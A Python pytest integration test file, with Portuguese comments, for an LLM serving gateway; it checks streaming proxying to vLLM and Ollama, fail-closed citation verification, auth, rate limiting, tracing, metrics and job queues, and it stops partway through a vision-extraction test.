"""Testes de integração httpx/WebSocket do gateway FastAPI de serving (`arkhe_serving_gateway`)."""

from __future__ import annotations

import ast
import asyncio
import base64
import hashlib
import hmac
import json
import logging
import re
import socket
import struct
import zlib
from collections.abc import AsyncIterator
from pathlib import Path
from typing import Any

import httpx
import pytest
from arkhe_serving_gateway import (
    PROBLEM_JSON_CONTENT_TYPE,
    ArkheAskCitationVerifier,
    ArkheNativeCitationVerifier,
    AsyncClosableProtocol,
    AsyncInferenceJobRequest,
    CanaryRegistry,
    CitationGateMode,
    CitationProofContract,
    ContainmentLevel,
    DlpViolationReason,
    EgressDlpPolicy,
    EgressDlpScanner,
    EvidenceChunk,
    ExecutionState,
    FinalitySinkState,
    GatewayConfig,
    IdempotencyConflictError,
    InMemoryJobQueue,
    JobStatus,
    PiperStreamingTtsAdapter,
    ProblemDetails,
    R0ReceiptContract,
    ReceiptEpochHeader,
    RedisJobQueue,
    ServingBackend,
    ServingStreamRequest,
    StreamEvent,
    StreamEventType,
    SyntheticProvenanceTag,
    TranscriptChunk,
    TripwireChannel,
    TripwireSeverity,
    TtsAntiDeepfakeGate,
    TtsAntiDeepfakeRejectedError,
    TtsAudioChunk,
    TtsVoicePolicy,
    UpstreamInferenceProxy,
    UpstreamServingError,
    VisionExtractRequest,
    VoiceEventType,
    WhisperStreamingSttAdapter,
    create_serving_gateway_app,
    derive_serving_epistemic_state,
)
from arkhe_serving_gateway.contracts import validate_upstream_url
from arkhe_serving_gateway.gateway import _build_upstream_async_client
from pydantic import ValidationError
from starlette.testclient import TestClient
from starlette.websockets import WebSocketDisconnect


def _parse_sse_events(body: str) -> list[dict[str, Any]]:
    """Extrai blocos `event:` / `data:` de uma resposta `text/event-stream`."""
    events: list[dict[str, Any]] = []
    for block in body.strip().split("\n\n"):
        if not block.strip():
            continue
        event_name = None
        data_raw = None
        for line in block.splitlines():
            if line.startswith("event:"):
                event_name = line[len("event:") :].strip()
            elif line.startswith("data:"):
                data_raw = line[len("data:") :].strip()
        assert event_name is not None and data_raw is not None, f"Bloco SSE inválido: {block!r}"
        parsed = json.loads(data_raw)
        assert parsed["event"] == event_name
        events.append(parsed)
    return events


def _vllm_sse_bytes(tokens: list[str]) -> bytes:
    lines: list[str] = []
    for tok in tokens:
        chunk = json.dumps({"choices": [{"delta": {"content": tok}}]})
        lines.append(f"data: {chunk}\n\n")
    lines.append("data: [DONE]\n\n")
    return "".join(lines).encode("utf-8")


def _ollama_ndjson_bytes(tokens: list[str]) -> bytes:
    lines = [
        json.dumps({"message": {"role": "assistant", "content": tok}, "done": False})
        for tok in tokens
    ]
    lines.append(json.dumps({"message": {"role": "assistant", "content": ""}, "done": True}))
    return ("\n".join(lines) + "\n").encode("utf-8")


def test_sse_stream_proxies_vllm_and_enforces_citation_gate(
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Testa proxy SSE para vLLM + gate de citações + observabilidade (traceparent, JSON logs e /metrics)."""
    captured_requests: list[tuple[str, dict[str, Any], dict[str, str]]] = []
    expected_traceparent = "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01"
    expected_tracestate = "arkhe=gateway"

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        captured_requests.append((str(request.url), body, dict(request.headers)))
        if request.url.path == "/v1/chat/completions":
            if "unsupported" in body["messages"][0]["content"]:
                return httpx.Response(
                    200,
                    content=_vllm_sse_bytes(["O protocolo ", "usa ", "RSA-1024."]),
                    headers={"content-type": "text/event-stream"},
                )
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["O protocolo ", "usa ", "ML-DSA-65."]),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            assert request.headers.get("X-Tenant-Id") == "tenant-br"
            if "RSA-1024" in body.get("answer", ""):
                return httpx.Response(
                    422,
                    json={
                        "error": "unsupported_claim",
                        "entity": "RSA-1024",
                        "chunk": "ev-1",
                    },
                )
            return httpx.Response(
                200,
                json={
                    "answer": body["answer"],
                    "claims": body.get("claims", []),
                    "citation_proof": {
                        "tenant_id": "tenant-br",
                        "evidence_ids": ["ev-1"],
                        "record_digest": "ab" * 32,
                    },
                },
            )
        return httpx.Response(404)

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        config = GatewayConfig(
            vllm_base_url="http://vllm.local",
            arkhe_ask_url="http://arkhe-ask.local",
            citation_gate_mode=CitationGateMode.ARKHE_ASK,
            allow_insecure_unauthenticated=True,
        )
        app = create_serving_gateway_app(
            config,
            upstream_client=mock_client,
            verifier=ArkheAskCitationVerifier("http://arkhe-ask.local", client=mock_client),
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 1) Caminho feliz: proxy SSE vLLM -> gate arkhe-ask aprova e propaga traceparent/tracestate.
            ok_resp = await client.post(
                "/v1/serving/stream",
                headers={
                    "traceparent": expected_traceparent,
                    "tracestate": expected_tracestate,
                },
                json={
                    "tenant_id": "tenant-br",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "Qual assinatura pós-quântica o Arkhe usa?",
                    "evidence": [{"id": "ev-1", "text": "O protocolo Arkhe usa ML-DSA-65."}],
                    "claims": [{"text": "O protocolo usa ML-DSA-65.", "evidence_id": "ev-1"}],
                },
            )
            assert ok_resp.status_code == 200
            assert ok_resp.headers["content-type"].startswith("text/event-stream")
            assert ok_resp.headers.get("traceparent") == expected_traceparent
            assert ok_resp.headers.get("tracestate") == expected_tracestate
            events = _parse_sse_events(ok_resp.text)
            token_events = [e for e in events if e["event"] == StreamEventType.TOKEN.value]
            assert [e["delta"] for e in token_events] == ["O protocolo ", "usa ", "ML-DSA-65."]
            assert events[-2]["event"] == StreamEventType.CITATION_VERIFIED.value
            assert events[-2]["citation_proof"]["record_digest"] == "ab" * 32
            assert events[-1]["event"] == StreamEventType.DONE.value
            assert events[-1]["answer"] == "O protocolo usa ML-DSA-65."

            # 2) Caminho fail-closed (SSE live): traceparent inválido deve gerar novo W3C traceparent.
            rej_resp = await client.post(
                "/v1/serving/stream",
                headers={"traceparent": "malformed-trace"},
                json={
                    "tenant_id": "tenant-br",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "Caso unsupported para testar recusa.",
                    "evidence": [{"id": "ev-1", "text": "O protocolo Arkhe usa ML-DSA-65."}],
                },
            )
            assert rej_resp.status_code == 200
            generated_tp = rej_resp.headers.get("traceparent", "")
            assert re.fullmatch(r"00-[0-9a-f]{32}-[0-9a-f]{16}-[0-9a-f]{2}", generated_tp)
            rej_events = _parse_sse_events(rej_resp.text)
            assert rej_events[-1]["event"] == StreamEventType.CITATION_REJECTED.value
            assert rej_events[-1]["error_code"] == "unsupported_claim"
            assert rej_events[-1]["http_status"] == 422
            assert rej_events[-1]["fail_closed"] is True
            assert all(e["event"] != StreamEventType.DONE.value for e in rej_events)

            # 3) Caminho fail-closed com buffer_until_verified=True: retorna HTTP 422 direto, zero tokens.
            buffered_rej = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-br",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "Caso unsupported com buffer.",
                    "evidence": [{"id": "ev-1", "text": "O protocolo Arkhe usa ML-DSA-65."}],
                    "buffer_until_verified": True,
                },
            )
            assert buffered_rej.status_code == 422
            assert buffered_rej.json()["error"] == "unsupported_claim"
            assert buffered_rej.json()["fail_closed"] is True

            # 4) Endpoint /metrics Prometheus text exposition 0.0.4.
            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            assert metrics_resp.headers["content-type"].startswith("text/plain; version=0.0.4")
            metrics_body = metrics_resp.text
            assert (
                'arkhe_serving_requests_total{method="POST",route="/v1/serving/stream",status_code="200"} 2'
                in metrics_body
            )
            assert (
                'arkhe_serving_requests_total{method="POST",route="/v1/serving/stream",status_code="422"} 1'
                in metrics_body
            )
            assert (
                'arkhe_serving_request_duration_seconds_count{method="POST",route="/v1/serving/stream"} 3'
                in metrics_body
            )

        await mock_client.aclose()

    with caplog.at_level(logging.INFO, logger="arkhe_serving_gateway"):
        asyncio.run(_run())

    vllm_calls = [
        (url, headers) for url, _, headers in captured_requests if "/v1/chat/completions" in url
    ]
    ask_calls = [(url, headers) for url, _, headers in captured_requests if "/v1/ask" in url]
    assert vllm_calls
    assert ask_calls
    assert vllm_calls[0][1].get("traceparent") == expected_traceparent
    assert vllm_calls[0][1].get("tracestate") == expected_tracestate
    assert ask_calls[0][1].get("traceparent") == expected_traceparent
    assert ask_calls[0][1].get("tracestate") == expected_tracestate

    json_logs = [json.loads(rec.getMessage()) for rec in caplog.records]
    matched_http_logs = [
        entry
        for entry in json_logs
        if entry.get("event") == "http_request"
        and entry.get("traceparent") == expected_traceparent
        and entry.get("route") == "/v1/serving/stream"
    ]
    assert len(matched_http_logs) == 1
    assert matched_http_logs[0]["service"] == "arkhe-serving-gateway"
    assert matched_http_logs[0]["trace_id"] == "4bf92f3577b34da6a3ce929d0e0e4736"
    assert matched_http_logs[0]["status_code"] == 200
    assert "timestamp" in matched_http_logs[0]
    assert matched_http_logs[0]["level"] == "INFO"


def test_sse_stream_proxies_ollama_and_verifies_via_arkhe_native() -> None:
    """Valida proxy NDJSON do Ollama e gate local `ArkheNativeCitationVerifier`."""

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        assert request.url.path == "/api/chat"
        prompt = body["messages"][0]["content"]
        if "negacao" in prompt:
            return httpx.Response(
                200,
                content=_ollama_ndjson_bytes(["O protocolo não usa BLAKE3."]),
            )
        return httpx.Response(
            200,
            content=_ollama_ndjson_bytes(["O protocolo ", "usa BLAKE3 ", "e ML-DSA-65."]),
        )

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                ollama_base_url="http://ollama.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            ok_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-local",
                    "model": "llama3.1:8b-instruct-q4_K_M",
                    "backend": ServingBackend.OLLAMA.value,
                    "quantization": "q4_K_M",
                    "prompt": "Qual hash canônico o protocolo usa?",
                    "evidence": [
                        {
                            "id": "chunk-42",
                            "tenant_id": "tenant-local",
                            "text": "O protocolo Arkhe usa BLAKE3 e ML-DSA-65 para recibos.",
                        }
                    ],
                },
            )
            assert ok_resp.status_code == 200
            events = _parse_sse_events(ok_resp.text)
            assert events[-1]["event"] == StreamEventType.DONE.value
            proof = events[-1]["citation_proof"]
            assert proof["verifier_backend"] == CitationGateMode.ARKHE_NATIVE.value
            assert proof["evidence_ids"] == ["chunk-42"]
            assert len(proof["record_digest"]) == 64

            # Polaridade invertida ("não") deve ser recusada fail-closed com 422.
            contradiction_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-local",
                    "model": "llama3.1:8b-instruct-q4_K_M",
                    "backend": ServingBackend.OLLAMA.value,
                    "prompt": "Teste negacao invertida.",
                    "evidence": [
                        {
                            "id": "chunk-42",
                            "tenant_id": "tenant-local",
                            "text": "O protocolo Arkhe usa BLAKE3.",
                        }
                    ],
                    "buffer_until_verified": True,
                },
            )
            assert contradiction_resp.status_code == 422
            assert contradiction_resp.json()["error"] == "semantic_contradiction"

        await mock_client.aclose()

    asyncio.run(_run())


def test_websocket_stream_proxies_tokens_and_enforces_citation_gate() -> None:
    """Valida streaming WebSocket com aprovação verificada, recusa fail-closed e propagação traceparent."""
    ws_traceparent = "00-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-bbbbbbbbbbbbbbbb-01"
    ws_tracestate = "arkhe=ws"
    captured_headers: list[dict[str, str]] = []

    def handler(request: httpx.Request) -> httpx.Response:
        captured_headers.append(dict(request.headers))
        body = json.loads(request.content.decode("utf-8"))
        if "alucinacao" in body["messages"][0]["content"]:
            return httpx.Response(200, content=_vllm_sse_bytes(["Usa MD5."]))
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa ", "BLAKE3."]))

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            api_bearer_token="segredo-ws",
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
    )

    ws_headers = {
        "Authorization": "Bearer segredo-ws",
        "traceparent": ws_traceparent,
        "tracestate": ws_tracestate,
    }
    with TestClient(app) as client:
        with client.websocket_connect("/v1/serving/ws", headers=ws_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ws",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Qual hash?",
                    "evidence": [{"id": "ev-ws", "text": "O sistema usa BLAKE3."}],
                }
            )
            frames = [ws.receive_json() for _ in range(4)]
            assert [f["event"] for f in frames] == [
                "token",
                "token",
                "citation_verified",
                "done",
            ]
            assert frames[-1]["answer"] == "Usa BLAKE3."

        with client.websocket_connect("/v1/serving/ws", headers=ws_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ws",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Teste alucinacao",
                    "evidence": [{"id": "ev-ws", "text": "O sistema usa BLAKE3."}],
                }
            )
            frames = [ws.receive_json() for _ in range(2)]
            assert frames[0]["event"] == "token"
            assert frames[1]["event"] == "citation_rejected"
            assert frames[1]["http_status"] == 422
            assert frames[1]["error_code"] == "unsupported_claim"

    assert captured_headers
    assert captured_headers[0].get("traceparent") == ws_traceparent
    assert captured_headers[0].get("tracestate") == ws_tracestate
    asyncio.run(mock_client.aclose())


def test_async_jobs_enqueue_poll_redis_celery_and_fail_closed_503(
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Valida fila assíncrona, propagação traceparent em Redis/Celery, logs JSON, /metrics e 503 fail-closed."""
    job_traceparent = "00-11111111111111111111111111111111-2222222222222222-01"
    job_tracestate = "arkhe=jobs"
    redis_job_id: str | None = None

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        queue = InMemoryJobQueue()
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=queue,
            run_background_worker=True,
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            health = await client.get("/healthz")
            assert health.status_code == 200
            assert health.json()["status"] == "ok"

            enqueue_resp = await client.post(
                "/v1/serving/jobs",
                json={
                    "queue_name": "arkhe.serving.batch",
                    "priority": 7,
                    "idempotency_key": "idem-1",
                    "request": {
                        "tenant_id": "tenant-job",
                        "model": "qwen2.5",
                        "backend": "vllm",
                        "prompt": "Resumo",
                        "evidence": [{"id": "ev-j", "text": "O sistema usa BLAKE3."}],
                    },
                },
            )
            assert enqueue_resp.status_code == 202
            job_id = enqueue_resp.json()["job_id"]

            # Aguarda conclusão do worker assíncrono em background.
            final_status: dict[str, Any] | None = None
            for _ in range(20):
                poll = await client.get(
                    f"/v1/serving/jobs/{job_id}",
                    headers={"X-Tenant-Id": "tenant-job"},
                )
                assert poll.status_code == 200
                final_status = poll.json()
                if final_status["status"] == JobStatus.COMPLETED.value:
                    break
                await asyncio.sleep(0.01)
            assert final_status is not None
            assert final_status["status"] == JobStatus.COMPLETED.value
            assert final_status["answer"] == "Usa BLAKE3."
            assert final_status["citation_proof"]["evidence_ids"] == ["ev-j"]

        # Testa RedisJobQueue + Celery dispatcher simulado e falha 503 fail-closed.
        class FakeRedis:
            def __init__(self, fail: bool = False) -> None:
                self.store: dict[str, str] = {}
                self.lists: dict[str, list[str]] = {}
                self.fail = fail

            async def set(self, key: str, value: str, ex: int | None = None) -> None:
                del ex
                if self.fail:
                    raise ConnectionError("redis down")
                self.store[key] = value

            async def rpush(self, queue_name: str, value: str) -> None:
                if self.fail:
                    raise ConnectionError("redis down")
                self.lists.setdefault(queue_name, []).append(value)

            async def get(self, key: str) -> str | None:
                if self.fail:
                    raise ConnectionError("redis down")
                return self.store.get(key)

            async def ping(self) -> bool:
                if self.fail:
                    raise ConnectionError("redis down")
                return True

        dispatched: list[tuple[str, dict[str, Any]]] = []

        def fake_celery_send_task(name: str, **kwargs: Any) -> str:
            dispatched.append((name, kwargs))
            return "celery-task-99"

        fake_redis = FakeRedis()
        redis_queue = RedisJobQueue(
            "redis://127.0.0.1:6379/0",
            redis_client=fake_redis,
            celery_dispatcher=fake_celery_send_task,
        )
        redis_app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            job_queue=redis_queue,
            run_background_worker=False,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=redis_app), base_url="http://gateway.test"
        ) as client:
            nonlocal redis_job_id
            r = await client.post(
                "/v1/serving/jobs",
                headers={
                    "traceparent": job_traceparent,
                    "tracestate": job_tracestate,
                },
                json={
                    "request": {
                        "tenant_id": "tenant-r",
                        "model": "qwen2.5",
                        "prompt": "Teste fila",
                        "evidence": [{"id": "e1", "text": "BLAKE3"}],
                    }
                },
            )
            assert r.status_code == 202
            assert r.headers.get("traceparent") == job_traceparent
            assert r.headers.get("tracestate") == job_tracestate
            redis_job_id = r.json()["job_id"]
            assert r.json()["celery_task_id"] == "celery-task-99"
            assert len(dispatched) == 1

            # Verifica propagação W3C traceparent no envelope Redis (set + rpush) e nos kwargs/headers Celery.
            stored_envelope = json.loads(fake_redis.store[f"arkhe:serving:job:{redis_job_id}"])
            assert stored_envelope["traceparent"] == job_traceparent
            assert stored_envelope["tracestate"] == job_tracestate
            queue_envelope = json.loads(fake_redis.lists["arkhe.serving.inference"][0])
            assert queue_envelope["job_id"] == redis_job_id
            assert queue_envelope["traceparent"] == job_traceparent
            assert dispatched[0][1]["kwargs"]["traceparent"] == job_traceparent
            assert dispatched[0][1]["kwargs"]["tracestate"] == job_tracestate
            assert dispatched[0][1]["headers"]["traceparent"] == job_traceparent
            assert dispatched[0][1]["headers"]["tracestate"] == job_tracestate

            # Confirma que GET /v1/serving/jobs/{job_id} lê o envelope Redis sem falhar na validação.
            poll_redis = await client.get(
                f"/v1/serving/jobs/{redis_job_id}",
                headers={"X-Tenant-Id": "tenant-r"},
            )
            assert poll_redis.status_code == 200
            assert poll_redis.json()["job_id"] == redis_job_id

            fake_redis.fail = True
            fail_resp = await client.post(
                "/v1/serving/jobs",
                json={
                    "request": {
                        "tenant_id": "tenant-r",
                        "model": "qwen2.5",
                        "prompt": "Teste fila indisponível",
                        "evidence": [{"id": "e1", "text": "BLAKE3"}],
                    }
                },
            )
            assert fail_resp.status_code == 503
            assert fail_resp.json()["fail_closed"] is True

            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            assert metrics_resp.headers["content-type"].startswith("text/plain; version=0.0.4")
            metrics_body = metrics_resp.text
            assert (
                'arkhe_serving_queue_enqueued_total{queue_name="arkhe.serving.inference",backend="vllm"} 1'
                in metrics_body
            )
            assert (
                'arkhe_serving_upstream_errors_total{backend="redis",error_code="redis_enqueue_failed"} 1'
                in metrics_body
            )

        await mock_client.aclose()

    with caplog.at_level(logging.INFO, logger="arkhe_serving_gateway"):
        asyncio.run(_run())

    assert redis_job_id is not None
    json_logs = [json.loads(rec.getMessage()) for rec in caplog.records]
    enqueued_logs = [
        entry
        for entry in json_logs
        if entry.get("event") == "job_enqueued" and entry.get("job_id") == redis_job_id
    ]
    assert len(enqueued_logs) == 1
    assert enqueued_logs[0]["service"] == "arkhe-serving-gateway"
    assert enqueued_logs[0]["traceparent"] == job_traceparent
    assert enqueued_logs[0]["trace_id"] == "11111111111111111111111111111111"
    assert enqueued_logs[0]["route"] == "/v1/serving/jobs"
    assert enqueued_logs[0]["status_code"] == 202


def test_gateway_auth_rate_limit_and_upstream_503_fail_closed() -> None:
    """Valida fail-closed padrão, autenticação 401, rate limit 429, validação 422 e falha upstream 503 sanitizada."""

    # 0) GatewayConfig() sem api_bearer_token e sem allow_insecure_unauthenticated=True deve falhar fechado.
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig()

    def failing_handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("secret-internal-dsn://upstream-offline:9999", request=request)

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(failing_handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                api_bearer_token="token-secreto",
                rate_limit_requests=1,
                rate_limit_window_seconds=60.0,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 1) Sem token -> 401
            unauth = await client.post(
                "/v1/serving/stream",
                json={"tenant_id": "t1", "model": "m1", "prompt": "oi"},
            )
            assert unauth.status_code == 401

            # 2) Com token válido, mas upstream offline -> 503 fail-closed sem vazar str(exc) bruto
            headers = {"Authorization": "Bearer token-secreto"}
            down = await client.post(
                "/v1/serving/stream",
                headers=headers,
                json={"tenant_id": "t1", "model": "m1", "prompt": "oi"},
            )
            assert down.status_code == 503
            down_body = down.json()
            assert down_body["fail_closed"] is True
            assert "secret-internal-dsn" not in down_body["detail"]

            # 3) Segunda requisição na mesma janela -> 429
            limited = await client.post(
                "/v1/serving/stream",
                headers=headers,
                json={"tenant_id": "t1", "model": "m1", "prompt": "oi"},
            )
            assert limited.status_code == 429

            # 4) Payload inválido (sem prompt e sem messages) -> 422
            invalid = await client.post(
                "/v1/serving/stream",
                headers=headers,
                json={"tenant_id": "t2", "model": "m1"},
            )
            assert invalid.status_code == 422

        await mock_client.aclose()

    asyncio.run(_run())


def test_vllm_sse_streaming_and_cancellation() -> None:
    """Garante contrato TTFT baixo no gateway vLLM SSE e cancelamento limpo do upstream."""
    upstream_closed = False
    verify_calls = 0

    class _DelayedVllmStream(httpx.AsyncByteStream):
        def __init__(self, *, delay_after_first: float) -> None:
            self._delay_after_first = delay_after_first

        async def __aiter__(self):
            first = json.dumps({"choices": [{"delta": {"content": "O protocolo "}}]})
            yield f"data: {first}\n\n".encode()
            await asyncio.sleep(self._delay_after_first)
            second = json.dumps({"choices": [{"delta": {"content": "usa ML-DSA-65."}}]})
            yield f"data: {second}\n\n".encode()
            yield b"data: [DONE]\n\n"

        async def aclose(self) -> None:
            nonlocal upstream_closed
            upstream_closed = True

    class _CountingVerifier(ArkheNativeCitationVerifier):
        async def verify(self, **kwargs: Any):
            nonlocal verify_calls
            verify_calls += 1
            return await super().verify(**kwargs)

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        delay = 0.05 if "cancelar" not in body["messages"][0]["content"] else 5.0
        return httpx.Response(
            200,
            stream=_DelayedVllmStream(delay_after_first=delay),
            headers={"content-type": "text/event-stream"},
        )

    async def _run() -> None:
        nonlocal upstream_closed, verify_calls
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
            ),
            upstream_client=mock_client,
            verifier=_CountingVerifier(),
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 1) Streaming incremental vLLM SSE: primeiro token emite ttft_ms antes do segundo token atrasado.
            async with client.stream(
                "POST",
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-ttft",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "Qual assinatura pós-quântica?",
                    "evidence": [{"id": "ev-1", "text": "O protocolo Arkhe usa ML-DSA-65."}],
                },
            ) as resp:
                assert resp.status_code == 200
                assert resp.headers.get("x-arkhe-stream-mode") == "low-ttft-live"
                raw_lines = [line async for line in resp.aiter_lines()]
            events = _parse_sse_events("\n".join(raw_lines))
            token_events = [e for e in events if e["event"] == StreamEventType.TOKEN.value]
            assert [e["delta"] for e in token_events] == ["O protocolo ", "usa ML-DSA-65."]
            assert isinstance(token_events[0]["ttft_ms"], float)
            assert token_events[0]["ttft_ms"] >= 0.0
            assert token_events[0]["ttft_ms"] < 50.0
            assert events[-2]["event"] == StreamEventType.CITATION_VERIFIED.value
            assert events[-1]["event"] == StreamEventType.DONE.value
            assert events[-1]["ttft_ms"] == token_events[0]["ttft_ms"]
            assert verify_calls == 1

        # 2) Cancelamento real via ASGI http.disconnect após o primeiro token:
        #    encerra o upstream imediatamente sem aguardar o segundo token nem executar verificador.
        upstream_closed = False
        verify_calls = 0
        body_bytes = json.dumps(
            {
                "tenant_id": "tenant-ttft",
                "model": "qwen2.5-7b-instruct",
                "backend": ServingBackend.VLLM.value,
                "prompt": "Caso cancelar após primeiro token.",
                "evidence": [{"id": "ev-1", "text": "O protocolo Arkhe usa ML-DSA-65."}],
            }
        ).encode()
        sent_request = False
        disconnect_ready = asyncio.Event()
        captured_chunks: list[bytes] = []
        response_status: int | None = None

        async def _receive() -> dict[str, Any]:
            nonlocal sent_request
            if not sent_request:
                sent_request = True
                return {"type": "http.request", "body": body_bytes, "more_body": False}
            await disconnect_ready.wait()
            return {"type": "http.disconnect"}

        async def _send(message: dict[str, Any]) -> None:
            nonlocal response_status
            if message["type"] == "http.response.start":
                response_status = int(message["status"])
            elif message["type"] == "http.response.body":
                chunk = bytes(message.get("body", b""))
                if chunk:
                    captured_chunks.append(chunk)
                    disconnect_ready.set()

        scope = {
            "type": "http",
            "asgi": {"version": "3.0"},
            "http_version": "1.1",
            "method": "POST",
            "scheme": "http",
            "path": "/v1/serving/stream",
            "raw_path": b"/v1/serving/stream",
            "query_string": b"",
            "headers": [
                (b"content-type", b"application/json"),
                (b"content-length", str(len(body_bytes)).encode()),
            ],
            "client": ("127.0.0.1", 50000),
            "server": ("gateway.test", 80),
        }
        cancel_started = asyncio.get_running_loop().time()
        await asyncio.wait_for(app(scope, _receive, _send), timeout=2.0)
        cancel_elapsed = asyncio.get_running_loop().time() - cancel_started

        assert response_status == 200
        assert cancel_elapsed < 2.0
        first_events = _parse_sse_events(b"".join(captured_chunks).decode("utf-8"))
        assert len(first_events) == 1
        assert first_events[0]["event"] == StreamEventType.TOKEN.value
        assert first_events[0]["delta"] == "O protocolo "
        assert isinstance(first_events[0]["ttft_ms"], float)
        assert upstream_closed is True
        assert verify_calls == 0

        await mock_client.aclose()

    asyncio.run(_run())


def _build_minimal_png(width: int = 16, height: int = 12, extra_chunk_bytes: int = 0) -> bytes:
    """Constrói um PNG mínimo válido com dimensões configuráveis para testes determinísticos."""

    def _chunk(tag: bytes, data: bytes) -> bytes:
        crc = zlib.crc32(tag + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", crc)

    ihdr = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    raw_scanline = b"\x00" + (b"\x00\x00\x00" * max(1, min(width, 4)))
    idat = zlib.compress(raw_scanline)
    parts = [b"\x89PNG\r\n\x1a\n", _chunk(b"IHDR", ihdr), _chunk(b"IDAT", idat)]
    if extra_chunk_bytes > 0:
        parts.append(_chunk(b"tEXt", b"k\x00" + (b"x" * extra_chunk_bytes)))
    parts.append(_chunk(b"IEND", b""))
    return b"".join(parts)


def test_vision_extract_enforces_payload_cap_and_returns_grounded_regions() -> None:
    """Valida limites de payload/resolução/MIME, auth/rate-limit/503 e regiões ancoradas ao `image_sha256`."""
    upstream_calls: list[tuple[str, dict[str, Any]]] = []
    signing_key = b"arkhe-vision-test-signing-key-32b"

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        upstream_calls.append((str(request.url), body))
        if request.url.path == "/v1/chat/completions":
            structured = {
                "extracted_text": "Contrato Arkhe #42\nAssinatura ML-DSA-65",
                "regions": [
                    {
                        "region_id": "reg-header",
                        "label": "heading",
                        "text": "Contrato Arkhe #42",
                        "bbox": [0.05, 0.05, 0.90, 0.25],
                        "confidence": 0.98,
                    },
                    {
                        "region_id": "reg-sig",
                        "label": "paragraph",
                        "text": "Assinatura ML-DSA-65",
                        "bbox": [0.05, 0.30, 0.85, 0.55],
                        "confidence": 0.95,
                    },
                ],
            }
            return httpx.Response(
                200,
                json={
                    "choices": [
                        {"message": {"role": "assistant", "content": json.dumps(structured)}}
                    ]
                },
            )
        if request.url.path == "/api/chat":
            structured_ollama = {
                "extracted_text": "Recibo Ollama Vision",
                "regions": [
                    {
                        "region_id": "ol-1",
                        "label": "text",
                        "text": "Recibo Ollama Vision",
                        "bbox": [0.1, 0.1, 0.8, 0.4],
                        "confidence": 0.91,
                    }
                ],
            }
            return httpx.Response(
                200,
                json={
                    "message": {"role": "assistant", "content": json.dumps(structured_ollama)},
                    "done": True,
                },
